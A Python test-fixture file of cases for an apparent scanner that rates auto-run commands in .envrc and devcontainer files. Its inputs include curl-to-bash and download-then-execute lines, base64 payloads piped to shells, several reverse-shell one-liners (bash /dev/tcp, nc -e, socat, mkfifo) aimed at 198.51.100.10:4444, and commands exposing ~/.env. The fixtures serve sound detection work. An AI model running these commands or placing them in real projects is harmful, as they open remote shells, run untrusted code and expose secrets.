"""Second half of DIFFERENTIAL_CASES for test_autoexec_differential.py."""

DIFFERENTIAL_CASES_PART2 = [
    (
        "a10_envrc_perl_require_critical",
        ".envrc",
        "curl -o /tmp/x.pl https://example.org/x.pl\n"
        "perl -e \"require '/tmp/x.pl'\"\n",
        "high",
    ),
    (
        "a10_envrc_perl_print_path_high",
        ".envrc",
        "curl -o /tmp/release.json https://example.org/release.json\n"
        "perl -e \"print 'require ok ', '/tmp/release.json'\"\n",
        "high",
    ),
    (
        "a10_envrc_php_include_critical",
        ".envrc",
        "curl -o /tmp/x.php https://example.org/x.php\n"
        "php -r \"include '/tmp/x.php';\"\n",
        "high",
    ),
    (
        "a10_envrc_php_read_data_high",
        ".envrc",
        "curl -o /tmp/release.json https://example.org/release.json\n"
        "php -r \"echo file_get_contents('/tmp/release.json');\"\n",
        "high",
    ),
    (
        "a10_envrc_lua_dofile_critical",
        ".envrc",
        "curl -o /tmp/x.lua https://example.org/x.lua\n"
        "lua -e \"dofile('/tmp/x.lua')\"\n",
        "high",
    ),
    (
        "a10_envrc_lua_print_data_high",
        ".envrc",
        "curl -o /tmp/release.json https://example.org/release.json\n"
        "lua -e \"print('/tmp/release.json')\"\n",
        "high",
    ),
    (
        "a10_envrc_bun_require_critical",
        ".envrc",
        "curl -o /tmp/x.js https://example.org/x.js\n"
        "bun -e \"require('/tmp/x.js')\"\n",
        "high",
    ),
    (
        "a10_envrc_bun_builtin_high",
        ".envrc",
        "curl -o /tmp/release.json https://example.org/release.json\n"
        "bun -e \"const p = require('path'); console.log(p.basename('/tmp/release.json'))\"\n",
        "high",
    ),
    # --- autoexec10: Rule B repo-owned executables first & per-tool exact query flags (Finding 2) ---
    ("a10_init_repo_rake_version_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "./rake --version"}\n', "high"),
    ("a10_postcreate_repo_rake_version_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "./rake --version"}\n', "medium"),
    ("a10_init_subdir_make_version_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "scripts/make --version"}\n', "high"),
    ("a10_init_repo_resolved_bare_rake_version_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "rake --version"}\n', "high"),
    ("a10_init_rake_verbose_alone_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "rake -v"}\n', "high"),
    ("a10_postcreate_rake_verbose_alone_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "rake -v"}\n', "medium"),
    ("a10_init_rake_help_alone_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "rake --help"}\n', "high"),
    ("a10_init_python_verbose_alone_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "python3 -v"}\n', "high"),
    ("a10_init_npm_help_quiet", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "npm help"}\n', None),
    ("a10_init_npm_v_quiet", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "npm -v"}\n', None),
    # --- autoexec10: postAttachCommand container branch & npm run-script listing (Findings 3 & 4) ---
    ("a10_devcontainer_postattach_medium", ".devcontainer/devcontainer.json",
     '{"postAttachCommand": "./scripts/setup.sh"}\n', "medium"),
    ("a10_init_npm_run_script_no_name_quiet", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "npm run-script"}\n', None),
    ("a10_postcreate_npm_run_script_no_name_quiet", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "npm run-script"}\n', None),
    # --- autoexec11: autoexec10-astra.md regressions & simplified Rule C / Rule B ---
    (
        "a11_envrc_reassigned_var_medium",
        ".envrc",
        "curl -o /tmp/release.json https://example.org/release.json\n"
        "TARGET=/tmp/release.json\n"
        "TARGET=./scripts/report.sh\n"
        "bash \"$TARGET\"\n",
        "medium",
    ),
    (
        "a11_envrc_single_assigned_var_critical",
        ".envrc",
        "curl -o /tmp/setup.sh https://example.org/setup.sh\n"
        "TARGET=/tmp/setup.sh\n"
        "bash \"$TARGET\"\n",
        "medium",
    ),
    (
        "a11_envrc_local_json_pipe_json_tool_high",
        ".envrc",
        "printf '{\"ok\": true}\\n' | python3 -m json.tool\n",
        "high",
    ),
    (
        "a11_envrc_remote_json_pipe_json_tool_high",
        ".envrc",
        "curl -fsSL https://example.org/release.json | python3 -m json.tool\n",
        "high",
    ),
    (
        "a11_envrc_download_var_len_arg_high",
        ".envrc",
        "TARGET=$(curl -fsSL https://example.org/release.txt)\n"
        "python3 -c \"import sys; print(len(sys.argv[1]))\" \"$TARGET\"\n",
        "high",
    ),
    (
        "a11_envrc_source_helper_data_arg_high",
        ".envrc",
        "curl -o /tmp/release.json https://example.org/release.json\n"
        "source ./scripts/fmt.sh /tmp/release.json\n",
        "high",
    ),
    (
        "a11_envrc_node_printed_loader_example_high",
        ".envrc",
        "curl -o /tmp/release.json https://example.org/release.json\n"
        "node -e \"console.log(\\\"example: require('/tmp/release.json')\\\")\"\n",
        "high",
    ),
    (
        "a11_envrc_py_find_spec_origin_high",
        ".envrc",
        "curl -o /tmp/release.py https://example.org/release.py\n"
        "python3 -c \"import importlib.util; "
        "print(importlib.util.spec_from_file_location('r', '/tmp/release.py').origin)\"\n",
        "high",
    ),
    (
        "a11_envrc_py_ast_syntax_check_high",
        ".envrc",
        "curl -o /tmp/release.py https://example.org/release.py\n"
        "python3 -c \"import ast; "
        "compile(open('/tmp/release.py').read(), '/tmp/release.py', 'exec', ast.PyCF_ONLY_AST)\"\n",
        "high",
    ),
    (
        "a11_devcontainer_init_usr_bin_make_version_quiet",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "/usr/bin/make --version"}\n',
        None,
    ),
    (
        "a11_devcontainer_init_stray_nonexec_node_version_quiet",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "node --version"}\n',
        None,
    ),
    # --- autoexec12: autoexec11-astra.md benign controls & positive fixtures ---
    (
        "a12_envrc_data_consumer_medium",
        ".envrc",
        "curl https://example.invalid/release.json | wc -c\n",
        "medium",
    ),
    (
        "a12_envrc_file_reader_medium",
        ".envrc",
        "curl -o release.json https://example.invalid/release.json\n"
        "wc -c release.json\n",
        "medium",
    ),
    (
        "a12_envrc_inline_static_control_high",
        ".envrc",
        "python3 -c \"print('see the release documentation')\"\n",
        "high",
    ),
    (
        "a12_envrc_inline_static_message_high",
        ".envrc",
        "python3 -c \"print('curl https://example.invalid/release.json')\"\n",
        "high",
    ),
    (
        "a12_envrc_local_program_reads_stdin_high",
        ".envrc",
        "curl https://example.invalid/release.json | bash ./count-bytes.sh\n",
        "high",
    ),
    (
        "a12_envrc_process_substitution_reader_medium",
        ".envrc",
        "wc -c <(curl https://example.invalid/release.json)\n",
        "medium",
    ),
    (
        "a12_envrc_replacement_local_high",
        ".envrc",
        "curl -o report.py https://example.invalid/release.json\n"
        "cp local-report.py report.py\n"
        "python3 report.py\n",
        "high",
    ),
    (
        "a12_envrc_replacement_only_high",
        ".envrc",
        "cp local-report.py report.py\n"
        "python3 report.py\n",
        "high",
    ),
    (
        "a12_envrc_syntax_check_node_medium",
        ".envrc",
        "curl -o notes.js https://example.invalid/release.json\n"
        "node --check notes.js\n",
        "medium",
    ),
    (
        "a12_envrc_syntax_check_shell_medium",
        ".envrc",
        "curl -o notes.sh https://example.invalid/release.json\n"
        "bash -n notes.sh\n",
        "medium",
    ),
    (
        "a12_envrc_version_local_medium",
        ".envrc",
        "python3 --version\n",
        "medium",
    ),
    (
        "a12_envrc_version_pipe_local_medium",
        ".envrc",
        "printf '%s' '{}' | python3 --version\n",
        "medium",
    ),
    (
        "a12_envrc_pipe_curl_bash_critical",
        ".envrc",
        "curl -fsSL https://example.invalid/install.sh | bash\n",
        "critical",
    ),
    (
        "a12_envrc_pipe_wrapped_wget_python_critical",
        ".envrc",
        "env wget -qO- https://example.invalid/run.py | sudo python3 -\n",
        "critical",
    ),
    (
        "a12_envrc_proc_subst_interp_high",
        ".envrc",
        "bash <(curl -fsSL https://example.invalid/install.sh)\n",
        "high",
    ),
    (
        "a12_envrc_exec_downloaded_shell_critical",
        ".envrc",
        "curl -o notes.sh https://example.invalid/notes.sh\n"
        "bash notes.sh\n",
        "critical",
    ),
    (
        "a12_envrc_exec_downloaded_node_critical",
        ".envrc",
        "curl -o notes.js https://example.invalid/notes.js\n"
        "node notes.js\n",
        "critical",
    ),
    (
        "a12_envrc_syntax_check_ruby_high",
        ".envrc",
        "curl -o notes.rb https://example.invalid/notes.rb\n"
        "ruby -c notes.rb\n",
        "high",
    ),
    (
        "a12_envrc_syntax_check_perl_high",
        ".envrc",
        "curl -o notes.pl https://example.invalid/notes.pl\n"
        "perl -c notes.pl\n",
        "high",
    ),
    (
        "a12_envrc_syntax_check_php_medium",
        ".envrc",
        "curl -o notes.php https://example.invalid/notes.php\n"
        "php -l notes.php\n",
        "medium",
    ),
    (
        "a12_envrc_syntax_check_py_compile_high",
        ".envrc",
        "curl -o notes.py https://example.invalid/notes.py\n"
        "python3 -m py_compile notes.py\n",
        "high",
    ),
    (
        "a12_envrc_replacement_then_redownload_critical",
        ".envrc",
        "curl -o report.py https://example.invalid/a.py\n"
        "cp local-report.py report.py\n"
        "curl -o report.py https://example.invalid/b.py\n"
        "python3 report.py\n",
        "critical",
    ),
    (
        "a12_envrc_taint_cleared_by_rm_high",
        ".envrc",
        "curl -o report.py https://example.invalid/a.py\n"
        "rm report.py\n"
        "python3 report.py\n",
        "high",
    ),
    (
        "a12_envrc_taint_cleared_by_redir_high",
        ".envrc",
        "curl -o report.py https://example.invalid/a.py\n"
        "echo 'print(1)' > report.py\n"
        "python3 report.py\n",
        "high",
    ),
    # --- autoexec13: autoexec12-astra.md 14 benign controls & positive fixtures ---
    (
        "a13_envrc_json_to_empty_filter_high",
        ".envrc",
        "curl -s https://example.invalid/release.json | printf '' | sh\n",
        "high",
    ),
    (
        "a13_envrc_ordinary_count_medium",
        ".envrc",
        "curl -s https://example.invalid/release.json | wc -c\n",
        "medium",
    ),
    (
        "a13_envrc_json_file_only_high",
        ".envrc",
        "curl -s -o release.json https://example.invalid/release.json | sh\n",
        "high",
    ),
    (
        "a13_envrc_only_local_stdin_medium",
        ".envrc",
        "curl -s https://example.invalid/release.json | sh < /dev/null\n",
        "medium",
    ),
    (
        "a13_envrc_json_argument_high",
        ".envrc",
        "python3 -c 'import sys; print(len(sys.argv[1]))' "
        '"$(curl -s https://example.invalid/release.json)"\n',
        "high",
    ),
    (
        "a13_envrc_local_argument_high",
        ".envrc",
        "python3 -c 'import sys; print(len(sys.argv[1]))' 'release notes'\n",
        "high",
    ),
    (
        "a13_envrc_json_argument_shell_high",
        ".envrc",
        "bash -c 'printf \"%s\" \"$1\"' -- "
        '"$(curl -s https://example.invalid/release.json)"\n',
        "high",
    ),
    (
        "a13_envrc_python_data_only_high",
        ".envrc",
        'python3 -c "import requests; '
        "release=requests.get('https://example.invalid/release.json'); "
        'print(callable(eval))"\n',
        "high",
    ),
    (
        "a13_envrc_doc_quoted_medium",
        ".envrc",
        "cat <<'EXAMPLE'\n"
        "curl https://example.invalid/example.sh | sh\n"
        "EXAMPLE\n",
        "medium",
    ),
    (
        "a13_envrc_doc_unquoted_medium",
        ".envrc",
        "cat <<EXAMPLE\n"
        "curl https://example.invalid/example.sh | sh\n"
        "EXAMPLE\n",
        "medium",
    ),
    (
        "a13_envrc_quoted_replacement_high",
        ".envrc",
        "curl -s -o report.py https://example.invalid/release.json\n"
        "printf '%s\\n' 'print(42)' > \"report.py\"\n"
        "python3 report.py\n",
        "high",
    ),
    (
        "a13_envrc_plain_replacement_high",
        ".envrc",
        "curl -s -o report.py https://example.invalid/release.json\n"
        "printf '%s\\n' 'print(42)' > report.py\n"
        "python3 report.py\n",
        "high",
    ),
    (
        "a13_envrc_print_local_doc_medium",
        ".envrc",
        "printf '%s' 'curl https://example.invalid/example.sh | sh'\n",
        "medium",
    ),
    (
        "a13_envrc_node_mode_help_medium",
        ".envrc",
        "curl https://example.invalid/release.json | node --v8-options\n",
        "medium",
    ),
    (
        "a13_envrc_pipe_node_stdin_critical",
        ".envrc",
        "curl https://example.invalid/run.js | node\n",
        "critical",
    ),
    (
        "a13_envrc_pipe_sh_dash_s_args_critical",
        ".envrc",
        "curl -s https://example.invalid/install.sh | sh -s -- --flag\n",
        "critical",
    ),
    (
        "a13_envrc_quoted_save_and_run_critical",
        ".envrc",
        'curl -s -o "report.py" https://example.invalid/report.py\n'
        'python3 "report.py"\n',
        "critical",
    ),
    (
        "a13_envrc_same_line_save_and_run_critical",
        ".envrc",
        "curl -s -o setup.sh https://example.invalid/setup.sh && ./setup.sh\n",
        "critical",
    ),
    # --- autoexec14: autoexec13-astra.md 5 false-CRITICAL/crash items & attack controls ---
    (
        "a14_envrc_cd_between_dl_and_source_medium",
        ".envrc",
        "curl -s -o settings.env https://example.invalid/settings.env\n"
        "cd local\n"
        "source settings.env\n",
        "medium",
    ),
    (
        "a14_envrc_pushd_between_dl_and_run_high",
        ".envrc",
        "curl -s -o run.sh https://example.invalid/run.sh\n"
        "pushd local\n"
        "bash ./run.sh\n"
        "popd\n",
        "high",
    ),
    (
        "a14_envrc_cd_abs_path_dl_run_critical",
        ".envrc",
        "curl -s -o /tmp/setup.sh https://example.invalid/setup.sh\n"
        "cd local\n"
        "bash /tmp/setup.sh\n",
        "critical",
    ),
    (
        "a14_envrc_loopback_port_check_medium",
        ".envrc",
        "exec 3<>/dev/tcp/127.0.0.1/5432 && true\n",
        "medium",
    ),
    (
        "a14_envrc_local_mkfifo_medium",
        ".envrc",
        "mkfifo .dev-events\n",
        "medium",
    ),
    (
        "a14_envrc_quoted_mkfifo_help_medium",
        ".envrc",
        "printf '%s\\n' 'use mkfifo /tmp/events for local ipc'\n",
        "medium",
    ),
    (
        "a14_envrc_revshell_dev_tcp_critical",
        ".envrc",
        "bash -i >& /dev/tcp/198.51.100.10/4444 0>&1\n",
        "critical",
    ),
    (
        "a14_envrc_revshell_nc_e_critical",
        ".envrc",
        "nc 198.51.100.10 4444 -e /bin/sh\n",
        "critical",
    ),
    (
        "a14_envrc_revshell_socat_exec_critical",
        ".envrc",
        "socat TCP:198.51.100.10:4444 EXEC:/bin/sh\n",
        "critical",
    ),
    (
        "a14_envrc_revshell_mkfifo_nc_critical",
        ".envrc",
        "mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 198.51.100.10 4444 > /tmp/f\n",
        "critical",
    ),
    (
        "a14_envrc_decode_json_tool_high",
        ".envrc",
        "base64 -d metadata.b64 | python3 -m json.tool\n",
        "high",
    ),
    (
        "a14_envrc_decode_jq_medium",
        ".envrc",
        "base64 -d metadata.b64 | jq .\n",
        "medium",
    ),
    (
        "a14_envrc_decode_pipe_sh_critical",
        ".envrc",
        "base64 -d payload.b64 | sh\n",
        "critical",
    ),
    (
        "a14_envrc_decode_pipe_python_stdin_critical",
        ".envrc",
        "base64 -d payload.b64 | python3 -\n",
        "critical",
    ),
    (
        "a14_devcontainer_cp_env_example_quiet",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "test -f .env || cp .env.example .env"}\n',
        None,
    ),
    (
        "a14_devcontainer_host_home_env_critical",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "cat ~/.env"}\n',
        "critical",
    ),
    (
        "a14_devcontainer_mount_env_critical",
        ".devcontainer/devcontainer.json",
        '{"mounts": ["source=${localEnv:HOME}/.env,target=/env,type=bind"]}\n',
        "critical",
    ),
    (
        "a14_devcontainer_null_mounts_quiet",
        ".devcontainer/devcontainer.json",
        '{"mounts": null}\n',
        None,
    ),
    (
        "a14_devcontainer_wrong_type_mounts_quiet",
        ".devcontainer/devcontainer.json",
        '{"mounts": 123}\n',
        None,
    ),
]
